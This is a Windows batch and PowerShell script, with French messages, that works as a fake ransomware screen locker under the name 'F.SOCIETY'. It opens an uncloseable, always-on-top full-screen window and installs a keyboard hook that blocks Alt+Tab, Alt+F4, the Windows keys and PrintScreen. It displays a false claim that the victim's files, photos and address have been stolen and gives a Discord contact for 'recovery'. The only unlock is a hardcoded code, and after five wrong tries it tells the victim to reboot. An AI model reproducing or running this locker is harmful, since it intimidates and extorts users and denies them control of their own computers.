@echo off
setlocal
if /i "%~1"=="h" goto run
if exist "%~dp0launch.vbs" (
    start "" wscript.exe //nologo "%~dp0launch.vbs"
    exit /b
)
:run
color 04
title F.SOCIETY
set "FSO_DIR=%~dp0"
set "PS1=%TEMP%\fso_%RANDOM%.ps1"

powershell -NoProfile -ExecutionPolicy Bypass -Command "$c=@(Get-Content -LiteralPath '%~f0'); $i=[Array]::LastIndexOf($c,'#PSSTART'); if($i -lt 0){exit 9}; Set-Content -LiteralPath '%PS1%' -Value $c[($i+1)..($c.Count-1)] -Encoding UTF8"
if errorlevel 1 (
    echo.
    echo Bloc de script introuvable dans le fichier.
    if /i not "%~1"=="h" pause
    exit /b
)

powershell -NoProfile -ExecutionPolicy Bypass -File "%PS1%"
set "RC=%ERRORLEVEL%"
if exist "%PS1%" del "%PS1%" >nul 2>&1
if not "%RC%"=="0" (
    echo.
    echo Code de sortie : %RC%
    if /i not "%~1"=="h" pause
)
exit /b
#PSSTART
try {
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

if ([string]::IsNullOrEmpty($env:FSO_DIR)) { $env:FSO_DIR = (Get-Location).Path }

$script:logo = Join-Path $env:FSO_DIR 'logo.png'
$script:dark = [System.Drawing.Color]::FromArgb(170, 0, 0)
$script:hot  = [System.Drawing.Color]::FromArgb(255, 70, 70)
$script:done = $false
$script:spin = $false
$script:locked = $false
$script:tries = 0
$script:flashOn = $false
$script:flashN = 0
$script:sz = 0
$script:font = $null
$script:img = $null
$script:ang = 0.0
$script:delta = 0.0
$script:sw = $null
$script:ia = $null
$script:samples = 16
$script:speed = 194400.0

$sig = @'
[DllImport("user32.dll")] public static extern bool SetProcessDPIAware();
[DllImport("winmm.dll")] public static extern uint timeBeginPeriod(uint p);
[DllImport("winmm.dll")] public static extern uint timeEndPeriod(uint p);
'@
$nat = Add-Type -MemberDefinition $sig -Name Nat -Namespace Fso -PassThru
[void][Fso.Nat]::SetProcessDPIAware()

$hook = @'
using System;
using System.Runtime.InteropServices;

public static class FsoKb {
    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN = 0x0100;
    private const int WM_SYSKEYDOWN = 0x0104;
    private static IntPtr _id = IntPtr.Zero;
    private static LowLevelKeyboardProc _proc = Callback;

    public delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr GetModuleHandle(string name);

    [DllImport("user32.dll")]
    private static extern short GetKeyState(int vk);

    public static bool Active = true;

    public static void Install() {
        if (_id != IntPtr.Zero) return;
        _id = SetWindowsHookEx(WH_KEYBOARD_LL, _proc, GetModuleHandle(null), 0);
    }

    public static void Remove() {
        if (_id != IntPtr.Zero) { UnhookWindowsHookEx(_id); _id = IntPtr.Zero; }
    }

    private static bool Down(int vk) { return (GetKeyState(vk) & 0x8000) != 0; }

    private static IntPtr Callback(int nCode, IntPtr wParam, IntPtr lParam) {
        if (nCode < 0 || !Active) return CallNextHookEx(_id, nCode, wParam, lParam);
        int msg = wParam.ToInt32();
        if (msg != WM_KEYDOWN && msg != WM_SYSKEYDOWN) return CallNextHookEx(_id, nCode, wParam, lParam);
        int vk = Marshal.ReadInt32(lParam);
        bool ctrl = Down(0x11);
        bool alt = Down(0x12);
        if (vk == 0x5B || vk == 0x5C) return (IntPtr)1;
        if (vk == 0x5D) return (IntPtr)1;
        if (vk == 0x2C) return (IntPtr)1;
        if (alt && (vk == 0x09 || vk == 0x1B || vk == 0x73 || vk == 0x20)) return (IntPtr)1;
        if (ctrl && (vk == 0x1B || vk == 0x10)) return (IntPtr)1;
        return CallNextHookEx(_id, nCode, wParam, lParam);
    }
}
'@
Add-Type -TypeDefinition $hook -Language CSharp

try {
    $cm = New-Object System.Drawing.Imaging.ColorMatrix
    $cm.Matrix00 = 1.0
    $cm.Matrix11 = 1.0
    $cm.Matrix22 = 1.0
    $cm.Matrix33 = [single](1.0 / $script:samples)
    $cm.Matrix44 = 1.0
    $script:ia = New-Object System.Drawing.Imaging.ImageAttributes
    $script:ia.SetColorMatrix($cm)
} catch { $script:ia = $null }

$script:art = @'
XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
XX                                                                          XX
XX   MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   XX
XX   MMMMMMMMMMMMMMMMMMMMMssssssssssssssssssssssssssMMMMMMMMMMMMMMMMMMMMM   XX
XX   MMMMMMMMMMMMMMMMss'''                          '''ssMMMMMMMMMMMMMMMM   XX
XX   MMMMMMMMMMMMyy''                                    ''yyMMMMMMMMMMMM   XX
XX   MMMMMMMMyy''                                            ''yyMMMMMMMM   XX
XX   MMMMMy''                                                    ''yMMMMM   XX
XX   MMMy'                                                          'yMMM   XX
XX   Mh'                                                              'hM   XX
XX   -                                                                  -   XX
XX                                                                          XX
XX   ::                                                                ::   XX
XX   MMhh.        ..hhhhhh..                      ..hhhhhh..        .hhMM   XX
XX   MMMMMh   ..hhMMMMMMMMMMhh.                .hhMMMMMMMMMMhh..   hMMMMM   XX
XX   ---MMM .hMMMMdd:::dMMMMMMMhh..        ..hhMMMMMMMd:::ddMMMMh. MMM---   XX
XX   MMMMMM MMmm''      'mmMMMMMMMMyy.  .yyMMMMMMMMmm'      ''mmMM MMMMMM   XX
XX   ---mMM ''             'mmMMMMMMMM  MMMMMMMMmm'             '' MMm---   XX
XX   yyyym'    .              'mMMMMm'  'mMMMMm'              .    'myyyy   XX
XX   mm''    .y'     ..yyyyy..  ''''      ''''  ..yyyyy..     'y.    ''mm   XX
XX           MN    .sMMMMMMMMMss.   .    .   .ssMMMMMMMMMs.    NM           XX
XX           N`    MMMMMMMMMMMMMN   M    M   NMMMMMMMMMMMMM    `N           XX
XX            +  .sMNNNNNMMMMMN+   `N    N`   +NMMMMMNNNNNMs.  +            XX
XX              o+++     ++++Mo    M      M    oM++++     +++o              XX
XX                                oo      oo                                XX
XX           oM                 oo          oo                 Mo           XX
XX         oMMo                M              M                oMMo         XX
XX       +MMMM                 s              s                 MMMM+       XX
XX      +MMMMM+            +++NNNN+        +NNNN+++            +MMMMM+      XX
XX     +MMMMMMM+       ++NNMMMMMMMMMN+    +NMMMMMMMMNN++       +MMMMMMM+     XX
XX     MMMMMMMMMNN+++NNMMMMMMMMMMMMMMNNNNMMMMMMMMMMMMMMNN+++NNMMMMMMMMM     XX
XX     yMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMy     XX
XX   m  yMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMy  m   XX
XX   MMm yMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMy mMM   XX
XX   MMMm .yyMMMMMMMMMMMMMMMM     MMMMMMMMMM     MMMMMMMMMMMMMMMMyy. mMMM   XX
XX   MMMMd   ''''hhhhh       odddo          obbbo        hhhh''''   dMMMM   XX
XX   MMMMMd             'hMMMMMMMMMMddddddMMMMMMMMMMh'             dMMMMM   XX
XX   MMMMMMd              'hMMMMMMMMMMMMMMMMMMMMMMh'              dMMMMMM   XX
XX   MMMMMMM-               ''ddMMMMMMMMMMMMMMdd''               -MMMMMMM   XX
XX   MMMMMMMM                   '::dddddddd::'                   MMMMMMMM   XX
XX   MMMMMMMM-                                                  -MMMMMMMM   XX
XX   MMMMMMMMM                                                  MMMMMMMMM   XX
XX   MMMMMMMMMy                                                yMMMMMMMMM   XX
XX   MMMMMMMMMMy.                                            .yMMMMMMMMMM   XX
XX   MMMMMMMMMMMMy.                                        .yMMMMMMMMMMMM   XX
XX   MMMMMMMMMMMMMMy.                                    .yMMMMMMMMMMMMMM   XX
XX   MMMMMMMMMMMMMMMMs.                                .sMMMMMMMMMMMMMMMM   XX
XX   MMMMMMMMMMMMMMMMMMss.           ....           .ssMMMMMMMMMMMMMMMMMM   XX
XX   MMMMMMMMMMMMMMMMMMMMNo         oNNNNo         oNMMMMMMMMMMMMMMMMMMMM   XX
XX                                                                          XX
XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
'@
$script:lines = $script:art -split "`r?`n"
$script:msg = @(
    'OOPSSS THE F.SOCIETY GET ALL YOUR FILES, ALL YOUR PHOTOS,',
    'YOUR ADDRESS, YOUR WHOLE PC HAS BEEN STOLEN.',
    'IF YOU WANT TO RECOVER EVERYTHING, CONTACT Y8DQQ ON DISCORD.'
)

$script:f = New-Object System.Windows.Forms.Form
$script:f.FormBorderStyle = 'None'
$script:f.StartPosition = 'Manual'
$script:f.Bounds = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$script:f.BackColor = [System.Drawing.Color]::Black
$script:f.TopMost = $true
$script:f.ShowInTaskbar = $false
$bf = [System.Reflection.BindingFlags]::Instance -bor [System.Reflection.BindingFlags]::NonPublic
$script:f.GetType().GetProperty('DoubleBuffered', $bf).SetValue($script:f, $true)

$script:tb = New-Object System.Windows.Forms.TextBox
$script:tb.BorderStyle = 'None'
$script:tb.BackColor = [System.Drawing.Color]::Black
$script:tb.ForeColor = [System.Drawing.Color]::FromArgb(210, 40, 40)
$script:tb.TextAlign = 'Center'
$script:tb.MaxLength = 30
$script:f.Controls.Add($script:tb)

$script:ft = New-Object System.Windows.Forms.Timer
$script:ft.Interval = 130

$script:f.Add_FormClosing({
    param($s, $e)
    if (-not $script:done) { $e.Cancel = $true }
})

$script:f.Add_FormClosed({
    try { [FsoKb]::Remove() } catch { }
    if ($null -ne $script:ia) { $script:ia.Dispose() }
    if ($null -ne $script:img) { $script:img.Dispose() }
})

$script:f.Add_Deactivate({
    if ($script:done) { return }
    $script:f.Activate()
    $script:f.BringToFront()
})

$script:f.Add_Shown({
    try {
        [FsoKb]::Install()
        $sg = '[DllImport("kernel32.dll")]public static extern IntPtr GetConsoleWindow();[DllImport("user32.dll")]public static extern bool ShowWindow(IntPtr h,int n);'
        $tp = Add-Type -MemberDefinition $sg -Name W2 -Namespace N2 -PassThru
        [void][N2.W2]::ShowWindow([N2.W2]::GetConsoleWindow(), 0)
    } catch { }
})

$script:spinLoop = {
    $nextAt = 0.0
    $prevRaw = 0.0
    $rampS = 0.6
    $rampAng = 0.5 * $script:speed * $rampS
    while ($true) {
        $t = $script:sw.Elapsed.TotalMilliseconds / 1000.0
        if ($t -ge 5.0) { break }
        if ($t -lt $rampS) {
            $a = $script:speed / $rampS
            $raw = 0.5 * $a * $t * $t
        } else {
            $raw = $rampAng + $script:speed * ($t - $rampS)
        }
        $script:delta = $raw - $prevRaw
        $prevRaw = $raw
        $script:ang = $raw % 360.0
        $script:f.Refresh()
        [System.Windows.Forms.Application]::DoEvents()
        $nextAt += 7.0
        $wait = $nextAt - $script:sw.Elapsed.TotalMilliseconds
        if ($wait -gt 0) { Start-Sleep -Milliseconds ([int][Math]::Round($wait)) }
        elseif ($wait -lt -150) { $nextAt = $script:sw.Elapsed.TotalMilliseconds }
    }
}

$script:tb.Add_KeyDown({
    param($s, $e)
    if ($e.KeyCode -eq 'Enter') {
        $e.SuppressKeyPress = $true
        if ($script:tb.Text.Trim() -ieq 'fsociety') {
            $script:tb.Hide()
            $script:ft.Stop()
            $script:flashOn = $false
            $script:done = $true
            if (Test-Path -LiteralPath $script:logo) {
                $script:img = [System.Drawing.Image]::FromFile($script:logo)
            }
            $script:spin = $true
            [System.Windows.Forms.Cursor]::Hide()
            [void][Fso.Nat]::timeBeginPeriod(1)
            $script:sw = [Diagnostics.Stopwatch]::StartNew()
            & $script:spinLoop
            [void][Fso.Nat]::timeEndPeriod(1)
            [System.Windows.Forms.Cursor]::Show()
            $script:f.Close()
        } else {
            $script:tries++
            $script:tb.Text = ''
            $script:flashN = 0
            if ($script:tries -ge 5) {
                $script:locked = $true
                $script:tb.Hide()
                [console]::beep(110, 900)
                $script:ft.Stop()
                $script:ft.Start()
            } else {
                [console]::beep(170, 400)
                $script:ft.Stop()
                $script:ft.Start()
            }
            $script:f.Invalidate()
        }
    }
})

$script:ft.Add_Tick({
    $script:flashN++
    $script:flashOn = -not $script:flashOn
    $script:f.Invalidate()
    if (-not $script:locked -and $script:flashN -ge 7) {
        $script:ft.Stop()
        $script:flashOn = $false
        $script:f.Invalidate()
    }
})

$script:f.Add_Paint({
    param($s, $e)
    $g = $e.Graphics
    $g.Clear([System.Drawing.Color]::Black)
    $cw = $script:f.ClientSize.Width
    $ch = $script:f.ClientSize.Height

    if ($script:spin) {
        if ($null -ne $script:img) {
            $g.InterpolationMode = 'HighQualityBilinear'
            $g.PixelOffsetMode = 'HighQuality'
            $g.CompositingQuality = 'HighQuality'
            $g.CompositingMode = 'SourceOver'
            $d = [Math]::Min($cw, $ch) * 0.6
            $sc = [Math]::Min($d / $script:img.Width, $d / $script:img.Height)
            $w = [single]($script:img.Width * $sc)
            $h = [single]($script:img.Height * $sc)
            $iw = [single]$script:img.Width
            $ih = [single]$script:img.Height
            $rf = [System.Drawing.RectangleF]::new([single](-$w / 2), [single](-$h / 2), $w, $h)
            $step = [single]($script:delta / $script:samples)
            $g.TranslateTransform([single]($cw / 2), [single]($ch / 2))
            if ($null -ne $script:ia) {
                for ($i = 0; $i -lt $script:samples; $i++) {
                    $g.Save()
                    $g.RotateTransform([single]($script:ang - $step * $i))
                    $g.DrawImage($script:img, $rf, [single]0, [single]0, $iw, $ih, [System.Drawing.GraphicsUnit]::Pixel, $script:ia)
                    $g.Restore()
                }
            } else {
                $g.RotateTransform([single]$script:ang)
                $g.DrawImage($script:img, $rf)
            }
            $g.ResetTransform()
        }
        return
    }

    $col = $script:dark
    if ($script:flashOn) { $col = $script:hot }
    $br = New-Object System.Drawing.SolidBrush($col)
    $hotbr = New-Object System.Drawing.SolidBrush($script:hot)

    $sizeW = ($cw * 0.85 / 78) / 0.55
    $sizeH = ($ch * 0.9 / 61) / 1.3
    $sz = [Math]::Floor([Math]::Min($sizeW, $sizeH))
    if ($sz -lt 5) { $sz = 5 }
    if ($sz -gt 40) { $sz = 40 }
    if ($script:sz -ne $sz) {
        if ($null -ne $script:font) { $script:font.Dispose() }
        $script:font = New-Object System.Drawing.Font('Consolas', $sz, [System.Drawing.FontStyle]::Regular, [System.Drawing.GraphicsUnit]::Pixel)
        $script:sz = $sz
        $script:tb.Font = $script:font
    }

    $sf = [System.Drawing.StringFormat]::GenericTypographic
    $charW = $g.MeasureString('X', $script:font, 1000, $sf).Width
    $lh = $script:font.GetHeight($g)
    $artW = $charW * 78
    $x0 = [Math]::Floor(($cw - $artW) / 2)
    $y = [Math]::Floor(($ch - ($lh * 61)) / 2)

    foreach ($ln in $script:lines) {
        if ($ln.Length -gt 0) { $g.DrawString($ln, $script:font, $br, $x0, $y, $sf) }
        $y += $lh
    }
    $y += $lh
    foreach ($m in $script:msg) {
        $mw = $g.MeasureString($m, $script:font, 1000, $sf).Width
        $g.DrawString($m, $script:font, $br, [Math]::Floor(($cw - $mw) / 2), $y, $sf)
        $y += $lh
    }
    $y += $lh

    if ($script:locked) {
        $l1 = 'ACCESS DENIED - SYSTEM LOCKED'
        $l2 = '5 TENTATIVES EPUISEES - SEUL UN REDEMARRAGE TE SORTIRA D ICI'
        $w1 = $g.MeasureString($l1, $script:font, 1000, $sf).Width
        $g.DrawString($l1, $script:font, $hotbr, [Math]::Floor(($cw - $w1) / 2), $y, $sf)
        $y += $lh
        $w2 = $g.MeasureString($l2, $script:font, 1000, $sf).Width
        $g.DrawString($l2, $script:font, $br, [Math]::Floor(($cw - $w2) / 2), $y, $sf)
        return
    }

    $lbl = 'ENTER ACCESS CODE  [' + ($script:tries + 1) + '/5] >'
    $lw = $g.MeasureString($lbl, $script:font, 1000, $sf).Width
    $g.DrawString($lbl, $script:font, $br, [Math]::Floor(($cw - $lw) / 2), $y, $sf)
    $y += $lh

    $tbW = [Math]::Floor($charW * 20)
    $tbH = [Math]::Floor($lh * 1.6)
    $tbX = [Math]::Floor(($cw - $tbW) / 2)
    $tbY = [Math]::Floor($y)
    if ($script:tb.Left -ne $tbX -or $script:tb.Top -ne $tbY -or $script:tb.Width -ne $tbW) {
        $script:tb.SetBounds($tbX, $tbY, $tbW, $tbH)
    }
})

[void]$script:f.ShowDialog()
exit 0
}
catch {
    try {
        Add-Type -AssemblyName System.Windows.Forms
        [void][System.Windows.Forms.MessageBox]::Show("ERREUR :`n`n" + $_.Exception.Message, 'F.SOCIETY')
    } catch { }
    Write-Host $_.Exception.Message
    exit 1
}
